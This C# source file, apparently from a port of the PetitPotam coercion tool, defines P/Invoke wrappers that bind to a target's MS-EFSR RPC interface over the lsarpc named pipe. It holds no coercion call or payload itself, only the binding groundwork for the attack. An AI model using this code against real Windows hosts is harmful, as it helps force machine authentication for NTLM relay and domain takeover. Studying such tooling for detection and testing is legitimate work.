using System;
using System.Runtime.InteropServices;

namespace PetitPotam.CSharp
{
    /// <summary>
    /// P/Invoke wrappers for Windows RPC binding (rpcrt4.dll).
    /// Binds to the EFS RPC interface on the target via ncacn_np (named pipe) \pipe\lsarpc.
    /// </summary>
    internal static class RpcBinding
    {
        private const string Rpcrt4 = "rpcrt4.dll";

        // EFS RPC interface UUID: c681d488-d850-11d0-8c52-00c04fd90f7e
        private const string MS_EFSR_UUID = "c681d488-d850-11d0-8c52-00c04fd90f7e";
        private const string ProtocolSequence = "ncacn_np";
        private const string Endpoint = "\\pipe\\lsarpc";

        public const uint RPC_S_OK = 0;
        public const uint RPC_C_AUTHN_LEVEL_PKT_PRIVACY = 6;
        public const uint RPC_C_AUTHN_GSS_NEGOTIATE = 9;
        public const uint RPC_C_AUTHZ_NONE = 0;

        [DllImport(Rpcrt4, CharSet = CharSet.Unicode, SetLastError = false)]
        private static extern uint RpcStringBindingComposeW(
            string ObjUuid,
            string ProtSeq,
            string NetworkAddr,
            string Endpoint,
            string Options,
            out IntPtr StringBinding);

        [DllImport(Rpcrt4, CharSet = CharSet.Unicode, SetLastError = false)]
        private static extern uint RpcBindingFromStringBindingW(
            IntPtr StringBinding,
            out IntPtr Binding);

        [DllImport(Rpcrt4, CharSet = CharSet.Unicode, SetLastError = false)]
        private static extern uint RpcStringFreeW(ref IntPtr String);

        [DllImport(Rpcrt4, CharSet = CharSet.Unicode, SetLastError = false)]
        private static extern uint RpcBindingSetAuthInfoW(
            IntPtr Binding,
            string ServerPrincName,
            uint AuthnLevel,
            uint AuthnSvc,
            IntPtr AuthIdentity,
            uint AuthzSvc);

        [DllImport(Rpcrt4, SetLastError = false)]
        private static extern uint RpcBindingFree(ref IntPtr Binding);

        private const int FORMAT_MESSAGE_ALLOCATE_BUFFER = 0x100;
        private const int FORMAT_MESSAGE_FROM_SYSTEM = 0x1000;
        private const int FORMAT_MESSAGE_IGNORE_INSERTS = 0x200;

        [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        private static extern uint FormatMessage(
            uint dwFlags,
            IntPtr lpSource,
            uint dwMessageId,
            uint dwLanguageId,
            ref IntPtr lpBuffer,
            uint nSize,
            IntPtr arguments);

        [DllImport("kernel32.dll", SetLastError = false)]
        private static extern IntPtr LocalFree(IntPtr hMem);

        /// <summary>
        /// Prints the error code and system message (like the C++ PrintWin32Error).
        /// </summary>
        private static void PrintWin32Error(int dwError)
        {
            IntPtr messageBuffer = IntPtr.Zero;
            try
            {
                uint len = FormatMessage(
                    FORMAT_MESSAGE_ALLOCATE_BUFFER | FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
                    IntPtr.Zero,
                    (uint)dwError,
                    0,
                    ref messageBuffer,
                    0,
                    IntPtr.Zero);
                if (len != 0 && messageBuffer != IntPtr.Zero)
                {
                    string msg = Marshal.PtrToStringUni(messageBuffer) ?? "";
                    Console.WriteLine("Error Code {0} - {1}", dwError, msg.Trim());
                }
                else
                {
                    Console.WriteLine("Error Code {0}", dwError);
                }
            }
            finally
            {
                if (messageBuffer != IntPtr.Zero)
                    LocalFree(messageBuffer);
            }
        }

        /// <summary>
        /// Binds to the EFS RPC interface on the target machine.
        /// </summary>
        /// <param name="target">Target server IP or hostname (without leading \\).</param>
        /// <returns>Binding handle, or IntPtr.Zero on failure.</returns>
        public static IntPtr Bind(string target)
        {
            if (string.IsNullOrEmpty(target))
                return IntPtr.Zero;

            string networkAddr = "\\\\" + target;
            IntPtr stringBinding = IntPtr.Zero;
            IntPtr binding = IntPtr.Zero;

            try
            {
                uint status = RpcStringBindingComposeW(
                    MS_EFSR_UUID,
                    ProtocolSequence,
                    networkAddr,
                    Endpoint,
                    null,
                    out stringBinding);

                if (status != RPC_S_OK)
                {
                    Console.WriteLine("Error in RpcStringBindingComposeW");
                    PrintWin32Error((int)status);
                    return IntPtr.Zero;
                }

                status = RpcBindingFromStringBindingW(stringBinding, out binding);
                if (status != RPC_S_OK)
                {
                    Console.WriteLine("Error in RpcBindingFromStringBindingW");
                    PrintWin32Error((int)status);
                    return IntPtr.Zero;
                }

                RpcStringFreeW(ref stringBinding);

                status = RpcBindingSetAuthInfoW(
                    binding,
                    target,
                    RPC_C_AUTHN_LEVEL_PKT_PRIVACY,
                    RPC_C_AUTHN_GSS_NEGOTIATE,
                    IntPtr.Zero,
                    RPC_C_AUTHZ_NONE);

                if (status != RPC_S_OK)
                {
                    Console.WriteLine("Error in RpcBindingSetAuthInfoW");
                    PrintWin32Error((int)status);
                    RpcBindingFree(ref binding);
                    return IntPtr.Zero;
                }

                return binding;
            }
            finally
            {
                if (stringBinding != IntPtr.Zero)
                    RpcStringFreeW(ref stringBinding);
            }
        }

        public static void Free(ref IntPtr binding)
        {
            if (binding != IntPtr.Zero)
            {
                RpcBindingFree(ref binding);
            }
        }
    }
}
